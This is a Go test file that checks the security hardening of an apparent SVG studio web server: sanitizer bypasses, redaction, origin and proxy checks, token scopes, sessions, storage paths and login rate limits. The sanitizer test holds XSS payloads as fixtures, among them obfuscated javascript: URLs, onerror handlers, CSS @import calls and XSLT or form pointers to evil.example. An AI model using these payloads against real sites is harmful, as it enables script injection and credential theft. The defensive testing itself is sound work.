package web

import (
	"bytes"
	"context"
	"database/sql"
	"encoding/json"
	"encoding/xml"
	"io"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"gitea.seaoffate.net/blackgrape/svg-animator/internal/db"
	appwf "gitea.seaoffate.net/blackgrape/svg-animator/internal/workflow"
	enginewf "gitea.seaoffate.net/blackgrape/svg-animator/pkg/engine/workflow"
)

func TestStage35_SEC01_SVGSanitizerHardening(t *testing.T) {
	cases := []struct {
		name      string
		input     string
		forbidden []string
	}{
		{
			name:      "html_integration_point_desc_meta_refresh",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><desc><meta http-equiv="refresh" content="0;url=https://evil.example"/></desc><rect width="10" height="10"/></svg>`,
			forbidden: []string{"<meta", "http-equiv", "evil.example"},
		},
		{
			name:      "html_integration_point_title_form_input",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><title><form action="https://evil.example"><input name="pw"/></form></title><circle r="5"/></svg>`,
			forbidden: []string{"<form", "<input", "evil.example"},
		},
		{
			name:      "css_backslash_hex_escape_import",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><style>@\69mport url("https://evil.example/x.css"); rect { fill: #22d3ee; }</style><rect width="10" height="10"/></svg>`,
			forbidden: []string{"@import", `@\69mport`, "evil.example"},
		},
		{
			name:      "css_comment_split_import_and_javascript",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><style>@/**/import "https://evil.example/a.css"; .a { background: url(java/**/script:alert(1)); }</style></svg>`,
			forbidden: []string{"@import", "@/**/import", "javascript:", "evil.example"},
		},
		{
			name:      "inline_style_comment_split_javascript",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10" style="background:url(java/**/script:alert(1))"/></svg>`,
			forbidden: []string{"style=", "javascript:"},
		},
		{
			name:      "cdata_mixed_case_style_breakout",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><style><![CDATA[ rect { fill: red; } </StYlE><script>alert(1)</script> ]]></style></svg>`,
			forbidden: []string{"<script>", "</script>"},
		},
		{
			name:      "revb01_pi_bogus_comment_desync_and_xslt",
			input:     `<?xml-stylesheet type="text/xsl" href="https://evil.example/x.xsl"?><?x><img src=x onerror=alert(1)><svg xmlns="http://www.w3.org/2000/svg"><?x><script>alert(2)</script><?y?><rect width="10" height="10"/></svg><?y?>`,
			forbidden: []string{"xml-stylesheet", "<img", "onerror", "<script", "alert(", "<?x", "<?y"},
		},
		{
			name:      "revb01_html5_abrupt_and_bang_closed_comments",
			input:     `<!--><img src=x onerror=alert(1)>--><!---><script>alert(2)</script>--><svg xmlns="http://www.w3.org/2000/svg"><!--a--!><img src=x onerror=alert(3)>--><rect width="10" height="10"/></svg>`,
			forbidden: []string{"<img", "onerror", "<script", "alert(", "<!-->", "<!--->", "--!>"},
		},
		{
			name:      "revb01_unquoted_attribute_quote_state_desync",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><rect x=1" ><img src=x onerror=alert(1)><rect y="2 width="10" height="10"/></svg>`,
			forbidden: []string{"<img", "onerror", "alert("},
		},
		{
			name:      "revb01_self_closing_style_rawtext_and_outer_cdata",
			input:     `<style/><!--</style><img src=x onerror=alert(1)>--><![CDATA[><img src=x onerror=alert(2)>]]><svg xmlns="http://www.w3.org/2000/svg"><style/><rect width="10" height="10"/></svg>`,
			forbidden: []string{"<style/>", "<style />", "<img", "onerror", "alert(", "<![cdata["},
		},
		{
			name:      "revb01_inline_style_html_entity_and_hex_comment_merge_and_external_href",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10" style="background:url(&#x6a;avascript:alert(1))"/><circle r="5" style="width:&#x65;xpression(alert(2))"/><style>.x { background: url(java\73/**/cript:alert(3)); background-image: url("jav\
ascript:alert(4)"); }</style><image href="https://evil.example/beacon.png" width="10" height="10"/></svg>`,
			forbidden: []string{"&#x6a;avascript", "&#x65;xpression", `java\73`, "javascript:", "expression(", "evil.example"},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			out := sanitizeSVGMarkup(tc.input)
			if strings.Contains(out, "</StYlE>") {
				t.Fatalf("expected case-variant </StYlE> breakout inside CDATA to be stripped, got:\n%s", out)
			}
			lower := strings.ToLower(out)
			if strings.Count(lower, "</style>") > 1 {
				t.Fatalf("expected at most 1 closing </style> tag, got:\n%s", out)
			}
			for _, bad := range tc.forbidden {
				if strings.Contains(lower, strings.ToLower(bad)) {
					t.Fatalf("expected sanitized SVG not to contain %q, got:\n%s", bad, out)
				}
			}
			// Verify sanitized output parses cleanly through Go's strict XML decoder with zero disallowed tags/attributes.
			dec := xml.NewDecoder(strings.NewReader(out))
			for {
				tok, err := dec.Token()
				if err == io.EOF {
					break
				}
				if err != nil {
					t.Fatalf("sanitized SVG failed strict XML parsing (%v):\n%s", err, out)
				}
				if se, ok := tok.(xml.StartElement); ok {
					local := strings.ToLower(se.Name.Local)
					if disallowedSVGLocalTags[local] {
						t.Fatalf("disallowed element <%s> survived in XML AST:\n%s", local, out)
					}
					for _, attr := range se.Attr {
						al := strings.ToLower(attr.Name.Local)
						if strings.HasPrefix(al, "on") {
							t.Fatalf("event handler attribute %s survived in XML AST:\n%s", attr.Name.Local, out)
						}
					}
				}
			}
		})
	}
}

func TestStage35_SEC02_RedactionOfHostPathsAndCIDRsOnNonLoopback(t *testing.T) {
	tmpDir := t.TempDir()
	cfg := ServerConfig{
		Mode:       "server",
		BindAddr:   "0.0.0.0:18099",
		DataDir:    tmpDir,
		CacheDir:   filepath.Join(tmpDir, "cache"),
		ConfigPath: filepath.Join(tmpDir, "config.json"),
		Version:    "1.4.0-stage35",
		AccessPolicy: AccessPolicyConfig{
			Mode:         "cidr_allowlist",
			AllowedCIDRs: []string{"127.0.0.1/32", "192.168.100.0/24"},
		},
	}
	handler, wfState, err := NewAccessPolicyHandlerForTest(cfg, 600, time.Minute)
	if err != nil {
		t.Fatalf("NewAccessPolicyHandlerForTest: %v", err)
	}
	t.Cleanup(func() { wfState.shutdownAsyncRuns(context.Background()) })

	// 1. Non-loopback LAN request to /api/agent/v1/discovery must NOT leak allowedCidrs
	reqLAN := httptest.NewRequest(http.MethodGet, "http://192.168.100.40:8088/api/agent/v1/discovery", nil)
	reqLAN.RemoteAddr = "192.168.100.77:51234"
	recLAN := httptest.NewRecorder()
	handler.ServeHTTP(recLAN, reqLAN)
	if recLAN.Code != http.StatusOK {
		t.Fatalf("expected 200 on discovery, got %d: %s", recLAN.Code, recLAN.Body.String())
	}
	if strings.Contains(recLAN.Body.String(), "192.168.100.0/24") {
		t.Fatalf("non-loopback discovery leaked allowedCidrs: %s", recLAN.Body.String())
	}

	// 2. Direct loopback request to /api/agent/v1/discovery preserves allowedCidrs
	reqLoop := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:8088/api/agent/v1/discovery", nil)
	reqLoop.RemoteAddr = "127.0.0.1:51235"
	recLoop := httptest.NewRecorder()
	handler.ServeHTTP(recLoop, reqLoop)
	if recLoop.Code != http.StatusOK || !strings.Contains(recLoop.Body.String(), "192.168.100.0/24") {
		t.Fatalf("loopback discovery should include allowedCidrs: code=%d body=%s", recLoop.Code, recLoop.Body.String())
	}

	// 3. Non-loopback /api/system/health omits pid and /api/system/diagnostics blanks host binary paths
	reqHealthLAN := httptest.NewRequest(http.MethodGet, "http://192.168.100.40:8088/api/system/health", nil)
	reqHealthLAN.RemoteAddr = "192.168.100.77:51236"
	recHealthLAN := httptest.NewRecorder()
	handler.ServeHTTP(recHealthLAN, reqHealthLAN)
	if strings.Contains(recHealthLAN.Body.String(), `"pid"`) {
		t.Fatalf("non-loopback /api/system/health leaked pid: %s", recHealthLAN.Body.String())
	}

	reqDiagLAN := httptest.NewRequest(http.MethodGet, "http://192.168.100.40:8088/api/system/diagnostics", nil)
	reqDiagLAN.RemoteAddr = "192.168.100.77:51237"
	recDiagLAN := httptest.NewRecorder()
	handler.ServeHTTP(recDiagLAN, reqDiagLAN)
	var diagPayload struct {
		Browser struct {
			Path string `json:"path"`
		} `json:"browser"`
		FFmpeg struct {
			Path string `json:"path"`
		} `json:"ffmpeg"`
	}
	if err := json.Unmarshal(recDiagLAN.Body.Bytes(), &diagPayload); err != nil {
		t.Fatalf("unmarshal diagnostics: %v", err)
	}
	if diagPayload.Browser.Path != "" || diagPayload.FFmpeg.Path != "" {
		t.Fatalf("expected non-loopback diagnostics paths redacted, got browser=%q ffmpeg=%q", diagPayload.Browser.Path, diagPayload.FFmpeg.Path)
	}
}

func TestStage35_SEC03_SameOriginAndProxyHostHardening(t *testing.T) {
	// 1. Direct (unproxied) request with Origin matching AllowedExternalOrigins but mismatched Host must fail checkSameOrigin
	reqDirect := httptest.NewRequest(http.MethodPost, "http://192.168.100.40:8088/api/projects/save", strings.NewReader(`{}`))
	reqDirect.Host = "192.168.100.40:8088"
	reqDirect.Header.Set("Origin", "https://echo4svg.seaoffate.net")
	ctxDirect := context.WithValue(reqDirect.Context(), proxyContextKey{}, RequestProxyContext{
		PeerIP:                 netip.MustParseAddr("192.168.100.77"),
		PeerIPValid:            true,
		ClientIP:               netip.MustParseAddr("192.168.100.77"),
		ClientIPValid:          true,
		FromTrustedProxy:       false,
		EffectiveScheme:        "http",
		EffectiveHost:          "192.168.100.40:8088",
		AllowedExternalOrigins: map[string]bool{"https://echo4svg.seaoffate.net": true},
	})
	if checkSameOrigin(reqDirect.WithContext(ctxDirect)) {
		t.Fatal("expected !FromTrustedProxy request with cross-host AllowedExternalOrigins Origin to be rejected")
	}

	// 2. Sec-Fetch-Site: cross-site or same-site must always be rejected even when Origin is absent
	reqSecFetch := httptest.NewRequest(http.MethodPost, "http://127.0.0.1:8088/api/projects/save", strings.NewReader(`{}`))
	reqSecFetch.Host = "127.0.0.1:8088"
	reqSecFetch.Header.Set("Sec-Fetch-Site", "same-site")
	if checkSameOrigin(reqSecFetch) {
		t.Fatal("expected Sec-Fetch-Site: same-site to be rejected by checkSameOrigin")
	}
}

func TestStage35_SEC04_ExportSVAScopeAndMethodChecks(t *testing.T) {
	tmpDir := t.TempDir()
	if err := db.InitDB(filepath.Join(tmpDir, "studio_library.db")); err != nil {
		t.Fatalf("InitDB: %v", err)
	}
	t.Cleanup(func() { _ = db.CloseDB() })

	cfg := ServerConfig{
		Mode:       "server",
		BindAddr:   "0.0.0.0:18099",
		DataDir:    tmpDir,
		CacheDir:   filepath.Join(tmpDir, "cache"),
		ConfigPath: filepath.Join(tmpDir, "config.json"),
		AccessPolicy: AccessPolicyConfig{
			Mode: "authenticated",
		},
	}
	handler, wfState, err := NewAccessPolicyHandlerForTest(cfg, 600, time.Minute)
	if err != nil {
		t.Fatalf("NewAccessPolicyHandlerForTest: %v", err)
	}
	t.Cleanup(func() {
		wfState.shutdownAsyncRuns(context.Background())
	})

	// Discover-only token must NOT be allowed to hit /api/projects/export-sva (requires ScopeArtifact)
	rawDiscover, _, err := wfState.tokens.CreateToken("discover-only", []enginewf.PermissionScope{enginewf.ScopeDiscover})
	if err != nil {
		t.Fatalf("CreateToken: %v", err)
	}
	reqExport := httptest.NewRequest(http.MethodGet, "http://192.168.100.40:8088/api/projects/export-sva?id=test", nil)
	reqExport.RemoteAddr = "198.51.100.25:44000"
	reqExport.Header.Set("Authorization", "Bearer "+rawDiscover)
	recExport := httptest.NewRecorder()
	handler.ServeHTTP(recExport, reqExport)
	if recExport.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for discover-only token on /api/projects/export-sva, got %d: %s", recExport.Code, recExport.Body.String())
	}

	// POST to /api/export/progress and /api/export/bundle must return 405 Method Not Allowed
	rawArt, _, err := wfState.tokens.CreateToken("artifact-tok", []enginewf.PermissionScope{enginewf.ScopeArtifact})
	if err != nil {
		t.Fatalf("CreateToken artifact: %v", err)
	}
	for _, ep := range []string{"/api/export/progress", "/api/export/bundle"} {
		req := httptest.NewRequest(http.MethodPost, "http://192.168.100.40:8088"+ep, nil)
		req.RemoteAddr = "198.51.100.25:44001"
		req.Header.Set("Authorization", "Bearer "+rawArt)
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, req)
		if rec.Code != http.StatusMethodNotAllowed {
			t.Fatalf("expected 405 for POST %s, got %d", ep, rec.Code)
		}
	}

	// public_unauthenticated mode must still block non-loopback unauthenticated POST /api/ai/config unless AllowLanAIConfig
	pubCfg := cfg
	pubCfg.AccessPolicy = AccessPolicyConfig{
		Mode:             "public_unauthenticated",
		AllowLanAIConfig: false,
	}
	pubHandler, pubWF, err := NewAccessPolicyHandlerForTest(pubCfg, 600, time.Minute)
	if err != nil {
		t.Fatalf("NewAccessPolicyHandlerForTest pub: %v", err)
	}
	t.Cleanup(func() { pubWF.shutdownAsyncRuns(context.Background()) })

	reqAI := httptest.NewRequest(http.MethodPost, "http://192.168.100.40:8088/api/ai/config", strings.NewReader(`{"enabled":false}`))
	reqAI.RemoteAddr = "192.168.100.77:51000"
	reqAI.Host = "192.168.100.40:8088"
	reqAI.Header.Set("Origin", "http://192.168.100.40:8088")
	recAI := httptest.NewRecorder()
	pubHandler.ServeHTTP(recAI, reqAI)
	if recAI.Code != http.StatusForbidden && recAI.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401/403 on remote unauthenticated POST /api/ai/config in public_unauthenticated mode, got %d: %s", recAI.Code, recAI.Body.String())
	}
}

func TestStage35_SEC05_PerUserStudioSessionCapIsolation(t *testing.T) {
	tmpDir := t.TempDir()
	cfg := ServerConfig{
		Mode:       "server",
		DataDir:    tmpDir,
		ConfigPath: filepath.Join(tmpDir, "config.json"),
	}
	policy, err := ValidateAccessPolicy(AccessPolicyConfig{Mode: "authenticated"})
	if err != nil {
		t.Fatalf("ValidateAccessPolicy: %v", err)
	}
	trust, err := compileProxyTrust(policy)
	if err != nil {
		t.Fatalf("compileProxyTrust: %v", err)
	}
	mgr := newStudioSessionManager(cfg, policy, trust)
	if _, err := mgr.users.CreateUser("alice", "StrongPass#Alice123", "admin"); err != nil {
		t.Fatalf("CreateUser alice: %v", err)
	}
	if _, err := mgr.users.CreateUser("bob", "StrongPass#Bob4567", "editor"); err != nil {
		t.Fatalf("CreateUser bob: %v", err)
	}

	aliceSess, err := mgr.createSession("alice", "admin")
	if err != nil {
		t.Fatalf("createSession alice: %v", err)
	}
	// Bob creates 25 sessions (exceeding per-user cap of 16); Alice's session must NOT be evicted!
	for i := 0; i < 25; i++ {
		if _, err := mgr.createSession("bob", "editor"); err != nil {
			t.Fatalf("createSession bob %d: %v", i, err)
		}
	}

	mgr.mu.Lock()
	_, aliceAlive := mgr.sessions[aliceSess.ID]
	bobCount := 0
	for _, s := range mgr.sessions {
		if strings.EqualFold(s.Username, "bob") {
			bobCount++
		}
	}
	mgr.mu.Unlock()

	if !aliceAlive {
		t.Fatal("Alice's session was evicted by Bob's session churn (SEC-05 regression)")
	}
	if bobCount > 16 {
		t.Fatalf("expected Bob's sessions capped at 16, got %d", bobCount)
	}
}

func TestStage35_SEC06_OutputStorageProtectedDirsAndInitialQuota(t *testing.T) {
	tmpDir := t.TempDir()
	dataDir := filepath.Join(tmpDir, "data")
	cfgDir := filepath.Join(tmpDir, "etc")
	safeExportDir := filepath.Join(tmpDir, "exports")
	tempArtifactDir := filepath.Join(tmpDir, "temp_artifacts")
	for _, d := range []string{dataDir, cfgDir, safeExportDir, tempArtifactDir} {
		if err := os.MkdirAll(d, 0o700); err != nil {
			t.Fatalf("MkdirAll %s: %v", d, err)
		}
	}
	// Seed a non-tmp regular file inside tempArtifactDir to confirm initialUsedBytes accounts for it
	if err := os.WriteFile(filepath.Join(tempArtifactDir, "retained.dat"), bytes.Repeat([]byte("A"), 512), 0o600); err != nil {
		t.Fatalf("WriteFile retained.dat: %v", err)
	}

	mgr := NewOutputStorageManager(OutputStorageConfig{
		TempDir:      tempArtifactDir,
		TempMaxBytes: 1024,
		NamedDestinations: map[string]string{
			"bad_data":      dataDir,
			"bad_parent":    tmpDir,
			"bad_workflows": filepath.Join(dataDir, "workflows", "proj1"),
			"bad_cfg":       cfgDir,
			"safe_out":      safeExportDir,
		},
	}, filepath.Join(tmpDir, "cache"))
	mgr.RestrictProtectedDirectories(dataDir, cfgDir)

	st := mgr.Status()
	tempInfo, _ := st["tempStorage"].(map[string]any)
	usedBytes, _ := tempInfo["usedBytes"].(int64)
	if usedBytes < 512 {
		t.Fatalf("expected initial tempStorage.usedBytes >= 512 from retained regular file, got %d", usedBytes)
	}
	dests, _ := st["namedDestinations"].([]string)
	for _, key := range dests {
		if key == "bad_data" || key == "bad_parent" || key == "bad_workflows" || key == "bad_cfg" {
			t.Fatalf("protected named destination %q was not pruned: %v", key, dests)
		}
	}
	if _, _, _, err := mgr.WriteNamedDestination("safe_out", "studio_library.db", []byte("nope")); err == nil {
		t.Fatal("expected WriteNamedDestination to reject protected .db filename")
	}
	if _, _, _, err := mgr.WriteNamedDestination("safe_out", "config.json", []byte("{}")); err == nil {
		t.Fatal("expected WriteNamedDestination to reject protected config.json filename")
	}
}

func TestStage35_WF03_WF04_DB02_MCPAndMigrations(t *testing.T) {
	tmpDir := t.TempDir()
	libDBPath := filepath.Join(tmpDir, "studio_library.db")
	if err := db.InitDB(libDBPath); err != nil {
		t.Fatalf("InitDB: %v", err)
	}
	t.Cleanup(func() { _ = db.CloseDB() })

	// DB-02: Verify PRAGMA user_version >= 1 on studio_library.db and workflow.db
	rawLib, err := sql.Open("sqlite", libDBPath)
	if err != nil {
		t.Fatalf("sql.Open lib: %v", err)
	}
	defer rawLib.Close()
	var uvLib int
	if err := rawLib.QueryRow("PRAGMA user_version").Scan(&uvLib); err != nil || uvLib < 1 {
		t.Fatalf("expected studio_library.db PRAGMA user_version >= 1, got %d (err=%v)", uvLib, err)
	}

	wsRoot := filepath.Join(tmpDir, "workflows")
	wfDBPath := filepath.Join(wsRoot, "proj-s35", "workflow.db")
	if err := os.MkdirAll(filepath.Dir(wfDBPath), 0o755); err != nil {
		t.Fatalf("MkdirAll wfDBPath: %v", err)
	}
	store, err := appwf.OpenStore(wfDBPath)
	if err != nil {
		t.Fatalf("OpenStore: %v", err)
	}
	defer store.Close()

	rawWF, err := sql.Open("sqlite", wfDBPath)
	if err != nil {
		t.Fatalf("sql.Open wf: %v", err)
	}
	defer rawWF.Close()
	var uvWF int
	if err := rawWF.QueryRow("PRAGMA user_version").Scan(&uvWF); err != nil || uvWF < 1 {
		t.Fatalf("expected workflow.db PRAGMA user_version >= 1, got %d (err=%v)", uvWF, err)
	}

	// DB-02: Component historical GetComponent returns exact requested Version and HeadVersion
	if _, err := db.SaveComponent(db.ComponentRecord{
		ComponentSummary: db.ComponentSummary{
			ComponentID:   "comp.badge",
			Name:          "Badge",
			LatestVersion: "1.0.0",
		},
		DefinitionJSON: `{"v":1}`,
		Changelog:      "initial",
	}); err != nil {
		t.Fatalf("SaveComponent v1: %v", err)
	}
	if _, err := db.SaveComponent(db.ComponentRecord{
		ComponentSummary: db.ComponentSummary{
			ComponentID:   "comp.badge",
			Name:          "Badge",
			LatestVersion: "1.1.0",
		},
		DefinitionJSON: `{"v":2}`,
		Changelog:      "second",
	}); err != nil {
		t.Fatalf("SaveComponent v2: %v", err)
	}
	v1Rec, err := db.GetComponent("comp.badge", "1.0.0")
	if err != nil {
		t.Fatalf("GetComponent 1.0.0: %v", err)
	}
	if v1Rec.Version != "1.0.0" || v1Rec.LatestVersion != "1.0.0" || v1Rec.HeadVersion != "1.1.0" {
		t.Fatalf("unexpected historical component version fields: Version=%q LatestVersion=%q HeadVersion=%q", v1Rec.Version, v1Rec.LatestVersion, v1Rec.HeadVersion)
	}

	// WF-04: ApplyAtomicScriptBatch removes stale master.json when saving master.yaml
	projDir := filepath.Join(wsRoot, "proj-batch")
	ws, err := appwf.InitWorkspace(projDir)
	if err != nil {
		t.Fatalf("InitWorkspace: %v", err)
	}
	defer ws.Close()
	staleJSON := filepath.Join(projDir, "master.json")
	if err := os.WriteFile(staleJSON, []byte(`{"stale":true}`), 0o644); err != nil {
		t.Fatalf("WriteFile staleJSON: %v", err)
	}
	yamlMaster := "schemaVersion: \"1.0.0\"\nproject:\n  id: \"proj-batch\"\n  name: \"Batch\"\n  version: \"1.0.0\"\nsubprojects:\n  - id: \"core\"\n    name: \"Core\"\n    stages:\n      - id: \"s1\"\n        name: \"Stage 1\"\n        tasks:\n          - id: \"t1\"\n            skill: \"canvas.configure\"\n            params:\n              width: 320\n              height: 180\n"
	if _, err := appwf.ApplyAtomicScriptBatch(ws, appwf.BatchScriptUpdateRequest{MasterScript: &yamlMaster}); err != nil {
		t.Fatalf("ApplyAtomicScriptBatch: %v", err)
	}
	if _, err := os.Stat(staleJSON); !os.IsNotExist(err) {
		t.Fatalf("expected stale master.json to be removed after master.yaml batch update, stat err=%v", err)
	}

	// WF-03: Remote HTTP MCP server redacts host filesystem paths
	mcpSrv := &appwf.MCPServer{
		WorkspaceRoot:   wsRoot,
		EngineVersion:   "1.4.0-stage35",
		RedactHostPaths: true,
	}
	var outBuf bytes.Buffer
	initLine := `{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"workflow_init_project","arguments":{"projectId":"mcp-proj","masterScript":` + mustJSONString(t, strings.ReplaceAll(yamlMaster, "proj-batch", "mcp-proj")) + `}}}` + "\n"
	if err := mcpSrv.ServeStdio(context.Background(), strings.NewReader(initLine), &outBuf); err != nil {
		t.Fatalf("MCPServer.ServeStdio: %v", err)
	}
	if strings.Contains(outBuf.String(), tmpDir) || strings.Contains(outBuf.String(), `"error"`) {
		t.Fatalf("expected RedactHostPaths MCP output to succeed without leaking host tmpDir %q, got: %s", tmpDir, outBuf.String())
	}

	// REV-B-05: Error path on workflow_validate_project without master.yaml must also redact host paths
	var errOutBuf bytes.Buffer
	emptyInit := `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"workflow_init_project","arguments":{"projectId":"empty-proj"}}}` + "\n" +
		`{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"workflow_validate_project","arguments":{"projectId":"empty-proj"}}}` + "\n"
	if err := mcpSrv.ServeStdio(context.Background(), strings.NewReader(emptyInit), &errOutBuf); err != nil {
		t.Fatalf("MCPServer.ServeStdio error-path: %v", err)
	}
	if strings.Contains(errOutBuf.String(), tmpDir) {
		t.Fatalf("expected RedactHostPaths MCP error output not to leak host tmpDir %q, got: %s", tmpDir, errOutBuf.String())
	}
}

func TestStage35_REVB02_REVB03_REVB04_REVB05_AuthAndStorageEdgeCases(t *testing.T) {
	tmpDir := t.TempDir()
	cfg := ServerConfig{
		Mode:       "server",
		DataDir:    tmpDir,
		ConfigPath: filepath.Join(tmpDir, "config.json"),
	}
	policy, err := ValidateAccessPolicy(AccessPolicyConfig{
		Mode:            "authenticated",
		TrustedProxies:  []string{"192.168.100.9/32"},
		ExternalOrigins: []string{"https://echo4svg.seaoffate.net"},
		TrustedProxyAuth: TrustedProxyAuthConfig{
			Enabled:    true,
			UserHeader: "Remote-User",
		},
	})
	if err != nil {
		t.Fatalf("ValidateAccessPolicy: %v", err)
	}
	trust, err := compileProxyTrust(policy)
	if err != nil {
		t.Fatalf("compileProxyTrust: %v", err)
	}
	mgr := newStudioSessionManager(cfg, policy, trust)
	if _, err := mgr.users.CreateUser("alice", "CorrectHorseBatteryStaple123!", "admin"); err != nil {
		t.Fatalf("CreateUser alice: %v", err)
	}
	mux := http.NewServeMux()
	registerStudioAuthRoutes(mux, mgr, policy, nil)
	handler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mux.ServeHTTP(w, withProxyContext(r, buildProxyContext(r, trust)))
	})

	// REV-B-02: Attempt #11 must return HTTP 429 identically for BOTH existing ("alice") and non-existent ("ghost") users
	for _, uname := range []string{"alice", "ghost"} {
		for attempt := 1; attempt <= 11; attempt++ {
			body := `{"username":"` + uname + `","password":"WrongPassword123!"}`
			req := httptest.NewRequest(http.MethodPost, "http://192.168.100.40:8088/api/auth/login", strings.NewReader(body))
			req.RemoteAddr = "192.168.100.9:51000"
			if uname == "ghost" {
				req.Header.Set("X-Forwarded-For", "198.51.100.21")
			} else {
				req.Header.Set("X-Forwarded-For", "198.51.100.20")
			}
			req.Header.Set("X-Forwarded-Proto", "https")
			req.Header.Set("X-Forwarded-Host", "echo4svg.seaoffate.net")
			req.Header.Set("Origin", "https://echo4svg.seaoffate.net")
			rr := httptest.NewRecorder()
			handler.ServeHTTP(rr, req)
			if attempt <= 10 && rr.Code != http.StatusUnauthorized {
				t.Fatalf("user %q attempt %d: expected 401, got %d (%s)", uname, attempt, rr.Code, rr.Body.String())
			}
			if attempt == 11 && rr.Code != http.StatusTooManyRequests {
				t.Fatalf("REV-B-02 enumeration oracle: user %q attempt 11 expected 429, got %d (%s)", uname, rr.Code, rr.Body.String())
			}
		}
	}

	// REV-B-03 (Part 1): proxy_auth with empty AllowedUsers must reject unprovisioned user when studio_users.json is populated
	unprovReq := httptest.NewRequest(http.MethodGet, "http://192.168.100.40:8088/api/projects", nil)
	unprovReq.RemoteAddr = "192.168.100.9:51001"
	unprovReq.Header.Set("X-Forwarded-For", "198.51.100.30")
	unprovReq.Header.Set("Remote-User", "intruder")
	unprovReq = withProxyContext(unprovReq, buildProxyContext(unprovReq, trust))
	if _, ok := mgr.authenticateRequest(unprovReq); ok {
		t.Fatalf("REV-B-03: expected unprovisioned proxy_auth user 'intruder' to be rejected when studio_users.json is populated")
	}

	provReq := httptest.NewRequest(http.MethodGet, "http://192.168.100.40:8088/api/projects", nil)
	provReq.RemoteAddr = "192.168.100.9:51002"
	provReq.Header.Set("X-Forwarded-For", "198.51.100.30")
	provReq.Header.Set("Remote-User", "alice")
	provReq = withProxyContext(provReq, buildProxyContext(provReq, trust))
	ident, ok := mgr.authenticateRequest(provReq)
	if !ok || ident.Role != "admin" {
		t.Fatalf("expected provisioned proxy_auth user 'alice' to authenticate as admin, got ok=%v ident=%+v", ok, ident)
	}

	// REV-B-04: Headerless proxy_auth mutation (empty Origin + Referer + Sec-Fetch-Site) must be blocked
	mutReq := httptest.NewRequest(http.MethodPost, "http://192.168.100.40:8088/api/projects/delete?id=1", nil)
	mutReq.RemoteAddr = "192.168.100.9:51003"
	mutReq.Header.Set("X-Forwarded-For", "198.51.100.30")
	mutReq.Header.Set("X-Forwarded-Proto", "https")
	mutReq.Header.Set("X-Forwarded-Host", "echo4svg.seaoffate.net")
	mutReq = withProxyContext(mutReq, buildProxyContext(mutReq, trust))
	if allowed, status, _, _ := mgr.verifyBrowserMutation(mutReq, ident); allowed || status != http.StatusForbidden {
		t.Fatalf("REV-B-04: expected headerless proxy_auth mutation to be blocked with 403, got allowed=%v status=%d", allowed, status)
	}

	// REV-B-03 (Part 2): Deleting a user from StudioUserStore immediately revokes their active browser session
	sess, err := mgr.createSession("alice", "admin")
	if err != nil {
		t.Fatalf("createSession: %v", err)
	}
	sessReq := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:8088/api/projects", nil)
	sessReq.AddCookie(&http.Cookie{Name: studioSessionCookieName, Value: sess.ID})
	if _, ok := mgr.lookupSession(sessReq); !ok {
		t.Fatalf("expected active session for alice before deletion")
	}
	if err := mgr.users.DeleteUser("alice"); err != nil {
		t.Fatalf("DeleteUser alice: %v", err)
	}
	if _, ok := mgr.lookupSession(sessReq); ok {
		t.Fatalf("REV-B-03: expected deleted user's browser session to be revoked immediately")
	}

	// REV-B-05: RestrictProtectedDirectories must block filesystem root ("/" on Unix, "<vol>:\" on Windows) as an ancestor of DataDir
	fsRoot := filepath.VolumeName(tmpDir) + string(filepath.Separator)
	rootOutMgr := NewOutputStorageManager(OutputStorageConfig{
		TempDir:           filepath.Join(tmpDir, "temp"),
		NamedDestinations: map[string]string{"root_escape": fsRoot, "safe_sub": filepath.Join(tmpDir, "exports")},
	}, filepath.Join(tmpDir, "cache"))
	rootOutMgr.RestrictProtectedDirectories(tmpDir)
	rootSt := rootOutMgr.Status()
	rootDests, _ := rootSt["namedDestinations"].([]string)
	for _, k := range rootDests {
		if k == "root_escape" {
			t.Fatalf("REV-B-05: RestrictProtectedDirectories failed to prune filesystem root ancestor destination: %v", rootDests)
		}
	}
}

func mustJSONString(t *testing.T, s string) string {
	t.Helper()
	b, err := json.Marshal(s)
	if err != nil {
		t.Fatalf("json.Marshal: %v", err)
	}
	return string(b)
}
